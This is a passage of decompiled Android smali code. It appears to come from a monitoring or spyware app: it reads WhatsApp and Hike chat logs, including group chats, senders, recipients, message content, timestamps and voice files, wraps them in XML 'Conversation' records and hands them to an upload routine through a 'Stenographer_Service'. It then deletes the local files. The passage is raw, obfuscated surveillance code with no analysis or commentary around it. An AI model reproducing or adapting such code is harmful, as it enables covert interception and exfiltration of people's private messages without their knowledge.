    const-string v10, " whatsapp "

    .line 85
    .line 86
    if-nez v1, :cond_3

    .line 87
    .line 88
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->length()I

    .line 89
    .line 90
    .line 91
    move-result v1

    .line 92
    if-lez v1, :cond_3

    .line 93
    .line 94
    invoke-static {v0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 95
    .line 96
    .line 97
    move-result-object v16

    .line 98
    sget-object v17, Ll/e;->o:Ljava/lang/String;

    .line 99
    .line 100
    new-instance v0, Ljava/lang/StringBuilder;

    .line 101
    .line 102
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 103
    .line 104
    .line 105
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 106
    .line 107
    .line 108
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 109
    .line 110
    .line 111
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 112
    .line 113
    .line 114
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 115
    .line 116
    .line 117
    move-result-object v18

    .line 118
    const-string v19, "1\n"

    .line 119
    .line 120
    move-object/from16 v0, p3

    .line 121
    .line 122
    move-object/from16 v1, p2

    .line 123
    .line 124
    move-object/from16 v20, v2

    .line 125
    .line 126
    move-object/from16 v2, v16

    .line 127
    .line 128
    move-object/from16 v21, v3

    .line 129
    .line 130
    move-object/from16 v3, v17

    .line 131
    .line 132
    move-object/from16 v16, v4

    .line 133
    .line 134
    move-object/from16 v4, v18

    .line 135
    .line 136
    move-object/from16 v22, v5

    .line 137
    .line 138
    move-object/from16 v5, v19

    .line 139
    .line 140
    invoke-static/range {v0 .. v5}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 141
    .line 142
    .line 143
    move-result v0

    .line 144
    sput-boolean v0, Lw/f;->g:Z

    .line 145
    .line 146
    new-instance v0, Ljava/lang/StringBuilder;

    .line 147
    .line 148
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 149
    .line 150
    .line 151
    sget-boolean v1, Lw/f;->g:Z

    .line 152
    .line 153
    if-eqz v1, :cond_2

    .line 154
    .line 155
    goto :goto_2

    .line 156
    :cond_2
    sput-boolean v12, Lw/f;->g:Z

    .line 157
    .line 158
    goto/16 :goto_a

    .line 159
    .line 160
    :cond_3
    move-object/from16 v20, v2

    .line 161
    .line 162
    move-object/from16 v21, v3

    .line 163
    .line 164
    move-object/from16 v16, v4

    .line 165
    .line 166
    move-object/from16 v22, v5

    .line 167
    .line 168
    :goto_2
    new-instance v1, Ljava/lang/StringBuilder;

    .line 169
    .line 170
    new-instance v2, Ljava/lang/StringBuilder;

    .line 171
    .line 172
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 173
    .line 174
    .line 175
    const-string v3, "<Conversation><GroupChat>"

    .line 176
    .line 177
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 178
    .line 179
    .line 180
    move-object/from16 v3, v22

    .line 181
    .line 182
    iget-object v4, v3, Lj1/u;->n:Ljava/lang/String;

    .line 183
    .line 184
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 185
    .line 186
    .line 187
    move-result-object v4

    .line 188
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 189
    .line 190
    .line 191
    const-string v4, "</GroupChat><Sender>"

    .line 192
    .line 193
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 194
    .line 195
    .line 196
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 197
    .line 198
    .line 199
    move-result-object v2

    .line 200
    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 201
    .line 202
    .line 203
    iget-object v2, v3, Lj1/u;->b:Ljava/lang/String;

    .line 204
    .line 205
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 206
    .line 207
    .line 208
    move-result-object v2

    .line 209
    invoke-static {v2}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 210
    .line 211
    .line 212
    move-result-object v2

    .line 213
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 214
    .line 215
    .line 216
    new-instance v2, Ljava/lang/StringBuilder;

    .line 217
    .line 218
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 219
    .line 220
    .line 221
    const-string v4, "</Sender><Recipient>"

    .line 222
    .line 223
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 224
    .line 225
    .line 226
    iget-object v4, v3, Lj1/u;->k:Ljava/lang/String;

    .line 227
    .line 228
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 229
    .line 230
    .line 231
    move-result-object v4

    .line 232
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 233
    .line 234
    .line 235
    const-string v4, "</Recipient><Content>"

    .line 236
    .line 237
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 238
    .line 239
    .line 240
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 241
    .line 242
    .line 243
    move-result-object v2

    .line 244
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 245
    .line 246
    .line 247
    iget-object v2, v3, Lj1/u;->m:Ljava/lang/String;

    .line 248
    .line 249
    move-object/from16 v4, v21

    .line 250
    .line 251
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 252
    .line 253
    .line 254
    move-result v2

    .line 255
    if-nez v2, :cond_5

    .line 256
    .line 257
    iget-object v9, v3, Lj1/u;->c:Ljava/lang/String;

    .line 258
    .line 259
    new-instance v2, Ljava/lang/StringBuilder;

    .line 260
    .line 261
    invoke-static {v6, v9}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 262
    .line 263
    .line 264
    move-result-object v5

    .line 265
    invoke-direct {v2, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 266
    .line 267
    .line 268
    invoke-static {v2}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 269
    .line 270
    .line 271
    move-result v5

    .line 272
    if-eqz v5, :cond_4

    .line 273
    .line 274
    goto/16 :goto_1

    .line 275
    .line 276
    :cond_4
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 277
    .line 278
    .line 279
    :goto_3
    move-object/from16 v17, v9

    .line 280
    .line 281
    goto :goto_4

    .line 282
    :cond_5
    iget-object v2, v3, Lj1/u;->c:Ljava/lang/String;

    .line 283
    .line 284
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 285
    .line 286
    .line 287
    move-result-object v2

    .line 288
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 289
    .line 290
    .line 291
    goto :goto_3

    .line 292
    :goto_4
    const-string v2, "</Content><TimeStamp>"

    .line 293
    .line 294
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 295
    .line 296
    .line 297
    iget-object v2, v3, Lj1/u;->d:Ljava/lang/String;

    .line 298
    .line 299
    invoke-virtual {v2, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 300
    .line 301
    .line 302
    move-result v2

    .line 303
    if-eqz v2, :cond_6

    .line 304
    .line 305
    move/from16 p1, v13

    .line 306
    .line 307
    :goto_5
    move-object v13, v8

    .line 308
    goto :goto_6

    .line 309
    :cond_6
    iget-object v8, v3, Lj1/u;->d:Ljava/lang/String;

    .line 310
    .line 311
    new-instance v2, Ljava/lang/StringBuilder;

    .line 312
    .line 313
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 314
    .line 315
    .line 316
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 317
    .line 318
    .line 319
    iget-object v5, v3, Lj1/u;->d:Ljava/lang/String;

    .line 320
    .line 321
    move/from16 p1, v13

    .line 322
    .line 323
    invoke-static {v5}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 324
    .line 325
    .line 326
    move-result-wide v12

    .line 327
    long-to-double v12, v12

    .line 328
    const-wide v21, 0x3f50624dd2f1a9fcL    # 0.001

    .line 329
    .line 330
    .line 331
    .line 332
    .line 333
    mul-double v12, v12, v21

    .line 334
    .line 335
    double-to-long v12, v12

    .line 336
    invoke-virtual {v2, v12, v13}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 337
    .line 338
    .line 339
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 340
    .line 341
    .line 342
    move-result-object v2

    .line 343
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 344
    .line 345
    .line 346
    goto :goto_5

    .line 347
    :goto_6
    const-string v2, "</TimeStamp><Flag>"

    .line 348
    .line 349
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 350
    .line 351
    .line 352
    iget-object v2, v3, Lj1/u;->a:Ljava/lang/String;

    .line 353
    .line 354
    const-string v5, "Incoming"

    .line 355
    .line 356
    invoke-virtual {v2, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 357
    .line 358
    .line 359
    move-result v2

    .line 360
    const/4 v5, 0x1

    .line 361
    xor-int/2addr v2, v5

    .line 362
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 363
    .line 364
    .line 365
    const-string v2, "</Flag><AppName>12</AppName><log_type>1</log_type></Conversation>"

    .line 366
    .line 367
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 368
    .line 369
    .line 370
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 371
    .line 372
    .line 373
    iget-object v1, v3, Lj1/u;->m:Ljava/lang/String;

    .line 374
    .line 375
    invoke-virtual {v1, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 376
    .line 377
    .line 378
    move-result v1

    .line 379
    if-nez v1, :cond_a

    .line 380
    .line 381
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->length()I

    .line 382
    .line 383
    .line 384
    move-result v1

    .line 385
    if-lez v1, :cond_a

    .line 386
    .line 387
    new-instance v1, Ljava/io/File;

    .line 388
    .line 389
    iget-object v2, v3, Lj1/u;->c:Ljava/lang/String;

    .line 390
    .line 391
    invoke-direct {v1, v2}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 392
    .line 393
    .line 394
    invoke-static {v1}, Lt/k;->i(Ljava/io/File;)J

    .line 395
    .line 396
    .line 397
    move-result-wide v1

    .line 398
    const-wide/16 v4, 0x7d0

    .line 399
    .line 400
    cmp-long v8, v1, v4

    .line 401
    .line 402
    if-gez v8, :cond_7

    .line 403
    .line 404
    const/4 v1, 0x1

    .line 405
    sput-boolean v1, Lw/f;->g:Z

    .line 406
    .line 407
    goto :goto_7

    .line 408
    :cond_7
    invoke-static {v0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 409
    .line 410
    .line 411
    move-result-object v2

    .line 412
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 413
    .line 414
    new-instance v0, Ljava/lang/StringBuilder;

    .line 415
    .line 416
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 417
    .line 418
    .line 419
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 420
    .line 421
    .line 422
    invoke-virtual {v0, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 423
    .line 424
    .line 425
    const-string v1, "\nvoice"

    .line 426
    .line 427
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 428
    .line 429
    .line 430
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 431
    .line 432
    .line 433
    move-result-object v5

    .line 434
    iget-object v8, v3, Lj1/u;->m:Ljava/lang/String;

    .line 435
    .line 436
    move-object/from16 v0, p3

    .line 437
    .line 438
    move-object/from16 v1, p2

    .line 439
    .line 440
    move-object v3, v4

    .line 441
    move-object v4, v5

    .line 442
    move-object v5, v8

    .line 443
    invoke-static/range {v0 .. v5}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 444
    .line 445
    .line 446
    move-result v0

    .line 447
    sput-boolean v0, Lw/f;->g:Z

    .line 448
    .line 449
    invoke-virtual/range {v16 .. v16}, Ljava/lang/ref/Reference;->clear()V

    .line 450
    .line 451
    .line 452
    :goto_7
    sget-boolean v0, Lw/f;->g:Z

    .line 453
    .line 454
    if-eqz v0, :cond_9

    .line 455
    .line 456
    sget-object v0, Lw/f;->f:Ljava/lang/String;

    .line 457
    .line 458
    const-string v12, "content"

    .line 459
    .line 460
    const-string v9, "whatsapp"

    .line 461
    .line 462
    const-string v10, "RecType"

    .line 463
    .line 464
    move-object v8, v14

    .line 465
    move v5, v11

    .line 466
    move-object v11, v0

    .line 467
    const/4 v2, 0x0

    .line 468
    move/from16 v1, p1

    .line 469
    .line 470
    move-object v0, v13

    .line 471
    move-object/from16 v13, v17

    .line 472
    .line 473
    invoke-virtual/range {v8 .. v13}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 474
    .line 475
    .line 476
    move-object v8, v0

    .line 477
    :cond_8
    move v11, v1

    .line 478
    move v13, v5

    .line 479
    const/4 v12, 0x0

    .line 480
    goto/16 :goto_8

    .line 481
    .line 482
    :cond_9
    const/4 v2, 0x0

    .line 483
    sput-boolean v2, Lw/f;->g:Z

    .line 484
    .line 485
    const/4 v12, 0x0

    .line 486
    goto/16 :goto_a

    .line 487
    .line 488
    :cond_a
    move/from16 v1, p1

    .line 489
    .line 490
    move v5, v11

    .line 491
    move-object v8, v13

    .line 492
    const/4 v2, 0x0

    .line 493
    iget-object v3, v3, Lj1/u;->m:Ljava/lang/String;

    .line 494
    .line 495
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 496
    .line 497
    .line 498
    move-result v3

    .line 499
    if-eqz v3, :cond_8

    .line 500
    .line 501
    if-nez v5, :cond_c

    .line 502
    .line 503
    invoke-static {v0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 504
    .line 505
    .line 506
    move-result-object v3

    .line 507
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 508
    .line 509
    new-instance v0, Ljava/lang/StringBuilder;

    .line 510
    .line 511
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 512
    .line 513
    .line 514
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 515
    .line 516
    .line 517
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 518
    .line 519
    .line 520
    move-object/from16 v9, v20

    .line 521
    .line 522
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 523
    .line 524
    .line 525
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 526
    .line 527
    .line 528
    move-result-object v9

    .line 529
    const-string v10, "1\n"

    .line 530
    .line 531
    move-object/from16 v0, p3

    .line 532
    .line 533
    move v11, v1

    .line 534
    move-object/from16 v1, p2

    .line 535
    .line 536
    const/4 v12, 0x0

    .line 537
    move-object v2, v3

    .line 538
    move-object v3, v4

    .line 539
    move-object v4, v9

    .line 540
    move v13, v5

    .line 541
    move-object v5, v10

    .line 542
    invoke-static/range {v0 .. v5}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 543
    .line 544
    .line 545
    move-result v0

    .line 546
    sput-boolean v0, Lw/f;->g:Z

    .line 547
    .line 548
    invoke-virtual/range {v16 .. v16}, Ljava/lang/ref/Reference;->clear()V

    .line 549
    .line 550
    .line 551
    sget-boolean v0, Lw/f;->g:Z

    .line 552
    .line 553
    if-eqz v0, :cond_b

    .line 554
    .line 555
    goto :goto_8

    .line 556
    :cond_b
    sput-boolean v12, Lw/f;->g:Z

    .line 557
    .line 558
    goto :goto_a

    .line 559
    :cond_c
    move v11, v1

    .line 560
    move v13, v5

    .line 561
    move-object/from16 v9, v20

    .line 562
    .line 563
    const/4 v12, 0x0

    .line 564
    sget-boolean v1, Lw/f;->g:Z

    .line 565
    .line 566
    if-eqz v1, :cond_10

    .line 567
    .line 568
    rem-int/lit8 v1, v13, 0x64

    .line 569
    .line 570
    if-nez v1, :cond_d

    .line 571
    .line 572
    if-lt v13, v11, :cond_e

    .line 573
    .line 574
    :cond_d
    add-int/lit8 v1, v11, -0x1

    .line 575
    .line 576
    if-ne v13, v1, :cond_10

    .line 577
    .line 578
    :cond_e
    invoke-static {v0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 579
    .line 580
    .line 581
    move-result-object v2

    .line 582
    sget-object v3, Ll/e;->o:Ljava/lang/String;

    .line 583
    .line 584
    new-instance v0, Ljava/lang/StringBuilder;

    .line 585
    .line 586
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 587
    .line 588
    .line 589
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 590
    .line 591
    .line 592
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 593
    .line 594
    .line 595
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 596
    .line 597
    .line 598
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 599
    .line 600
    .line 601
    move-result-object v4

    .line 602
    const-string v5, "1\n"

    .line 603
    .line 604
    move-object/from16 v0, p3

    .line 605
    .line 606
    move-object/from16 v1, p2

    .line 607
    .line 608
    invoke-static/range {v0 .. v5}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 609
    .line 610
    .line 611
    move-result v0

    .line 612
    sput-boolean v0, Lw/f;->g:Z

    .line 613
    .line 614
    invoke-virtual/range {v16 .. v16}, Ljava/lang/ref/Reference;->clear()V

    .line 615
    .line 616
    .line 617
    sget-boolean v0, Lw/f;->g:Z

    .line 618
    .line 619
    if-eqz v0, :cond_f

    .line 620
    .line 621
    goto :goto_8

    .line 622
    :cond_f
    sput-boolean v12, Lw/f;->g:Z

    .line 623
    .line 624
    goto :goto_a

    .line 625
    :cond_10
    :goto_8
    move-object/from16 v9, v17

    .line 626
    .line 627
    :goto_9
    add-int/lit8 v0, v13, 0x1

    .line 628
    .line 629
    move v13, v11

    .line 630
    move v11, v0

    .line 631
    goto/16 :goto_0

    .line 632
    .line 633
    :cond_11
    :goto_a
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 634
    .line 635
    .line 636
    move-result v0

    .line 637
    if-lez v0, :cond_14

    .line 638
    .line 639
    sget-boolean v0, Lw/f;->g:Z

    .line 640
    .line 641
    if-eqz v0, :cond_14

    .line 642
    .line 643
    invoke-virtual {v15, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 644
    .line 645
    .line 646
    move-result-object v0

    .line 647
    check-cast v0, Lj1/u;

    .line 648
    .line 649
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 650
    .line 651
    invoke-static {v0}, Ln1/f;->P1(Ljava/lang/String;)V

    .line 652
    .line 653
    .line 654
    new-instance v0, Ljava/lang/StringBuilder;

    .line 655
    .line 656
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 657
    .line 658
    .line 659
    sget-object v1, Ll/c;->Q:Ljava/lang/String;

    .line 660
    .line 661
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 662
    .line 663
    .line 664
    const-string v1, "_wa"

    .line 665
    .line 666
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 667
    .line 668
    .line 669
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 670
    .line 671
    .line 672
    move-result-object v0

    .line 673
    sget-object v1, Lcom/as/mainapp/Activity/timelimit/AppLimitService;->l:Ljava/lang/String;

    .line 674
    .line 675
    const-string v2, "com.whatsapp"

    .line 676
    .line 677
    invoke-virtual {v1, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    .line 678
    .line 679
    .line 680
    move-result v1

    .line 681
    if-eqz v1, :cond_12

    .line 682
    .line 683
    sget-object v1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 684
    .line 685
    invoke-virtual {v1, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    .line 686
    .line 687
    .line 688
    move-result v1

    .line 689
    if-nez v1, :cond_14

    .line 690
    .line 691
    :cond_12
    sget-boolean v1, Ly/f;->i:Z

    .line 692
    .line 693
    if-nez v1, :cond_14

    .line 694
    .line 695
    new-instance v1, Ljava/io/File;

    .line 696
    .line 697
    invoke-direct {v1, v0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 698
    .line 699
    .line 700
    invoke-virtual {v1}, Ljava/io/File;->exists()Z

    .line 701
    .line 702
    .line 703
    move-result v1

    .line 704
    if-eqz v1, :cond_14

    .line 705
    .line 706
    invoke-static {}, Lj1/k;->f()Z

    .line 707
    .line 708
    .line 709
    move-result v1

    .line 710
    if-eqz v1, :cond_13

    .line 711
    .line 712
    new-instance v1, Ljava/lang/StringBuilder;

    .line 713
    .line 714
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 715
    .line 716
    .line 717
    const-string v2, "del :"

    .line 718
    .line 719
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 720
    .line 721
    .line 722
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 723
    .line 724
    .line 725
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 726
    .line 727
    .line 728
    move-result-object v1

    .line 729
    const-string v2, "AccUpload.txt"

    .line 730
    .line 731
    const-string v3, "CycleUpload"

    .line 732
    .line 733
    invoke-static {v6, v3, v1, v2}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 734
    .line 735
    .line 736
    :cond_13
    new-instance v1, Ljava/io/File;

    .line 737
    .line 738
    invoke-direct {v1, v0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 739
    .line 740
    .line 741
    const/4 v0, 0x1

    .line 742
    invoke-static {v1, v0}, Lt/y;->p(Ljava/io/File;Z)V

    .line 743
    .line 744
    .line 745
    :cond_14
    return-object v7
.end method

.method public static declared-synchronized w(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 18

    .line 1
    move-object/from16 v0, p3

    .line 2
    .line 3
    const-class v7, Lw/f;

    .line 4
    .line 5
    monitor-enter v7

    .line 6
    :try_start_0
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 7
    .line 8
    .line 9
    move-result v1

    .line 10
    if-nez v1, :cond_0

    .line 11
    .line 12
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 13
    .line 14
    monitor-exit v7

    .line 15
    return-object v0

    .line 16
    :catchall_0
    move-exception v0

    .line 17
    goto/16 :goto_a

    .line 18
    .line 19
    :cond_0
    :try_start_1
    new-instance v1, Ljava/util/Vector;

    .line 20
    .line 21
    invoke-direct {v1}, Ljava/util/Vector;-><init>()V

    .line 22
    .line 23
    .line 24
    new-instance v14, Ln1/c;

    .line 25
    .line 26
    invoke-direct {v14, v0}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 27
    .line 28
    .line 29
    const-string v1, ""

    .line 30
    .line 31
    const-string v2, ""

    .line 32
    .line 33
    invoke-static {}, Ln1/f;->f0()Ljava/lang/String;

    .line 34
    .line 35
    .line 36
    move-result-object v3

    .line 37
    const-string v4, "hikelogs"

    .line 38
    .line 39
    const-string v5, ""

    .line 40
    .line 41
    invoke-virtual {v14, v4, v3, v5}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 42
    .line 43
    .line 44
    move-result-object v15

    .line 45
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 46
    .line 47
    .line 48
    move-result v13

    .line 49
    const/4 v12, 0x0

    .line 50
    move-object/from16 v16, v2

    .line 51
    .line 52
    move-object v11, v3

    .line 53
    const/4 v10, 0x0

    .line 54
    move-object v3, v1

    .line 55
    :goto_0
    if-ge v10, v13, :cond_3

    .line 56
    .line 57
    invoke-virtual {v15, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 58
    .line 59
    .line 60
    move-result-object v1

    .line 61
    move-object v9, v1

    .line 62
    check-cast v9, Lj1/u;

    .line 63
    .line 64
    iget-object v1, v9, Lj1/u;->m:Ljava/lang/String;

    .line 65
    .line 66
    const-string v2, "-1"

    .line 67
    .line 68
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 69
    .line 70
    .line 71
    move-result v1

    .line 72
    if-eqz v1, :cond_1

    .line 73
    .line 74
    move v12, v10

    .line 75
    move v8, v13

    .line 76
    :goto_1
    const/4 v10, 0x0

    .line 77
    goto/16 :goto_8

    .line 78
    .line 79
    :cond_1
    iget-object v1, v9, Lj1/u;->m:Ljava/lang/String;

    .line 80
    .line 81
    const-string v2, "1"

    .line 82
    .line 83
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 84
    .line 85
    .line 86
    move-result v1

    .line 87
    if-nez v1, :cond_4

    .line 88
    .line 89
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 90
    .line 91
    .line 92
    move-result v1

    .line 93
    if-lez v1, :cond_4

    .line 94
    .line 95
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 96
    .line 97
    new-instance v1, Ljava/lang/StringBuilder;

    .line 98
    .line 99
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 100
    .line 101
    .line 102
    const-string v2, " hike "

    .line 103
    .line 104
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 105
    .line 106
    .line 107
    invoke-virtual {v1, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 108
    .line 109
    .line 110
    const-string v2, "\n"

    .line 111
    .line 112
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 113
    .line 114
    .line 115
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 116
    .line 117
    .line 118
    move-result-object v5

    .line 119
    const-string v6, "1"

    .line 120
    .line 121
    move-object/from16 v1, p3

    .line 122
    .line 123
    move-object/from16 v2, p2

    .line 124
    .line 125
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 126
    .line 127
    .line 128
    move-result v1

    .line 129
    sput-boolean v1, Lw/f;->g:Z

    .line 130
    .line 131
    const-string v3, ""

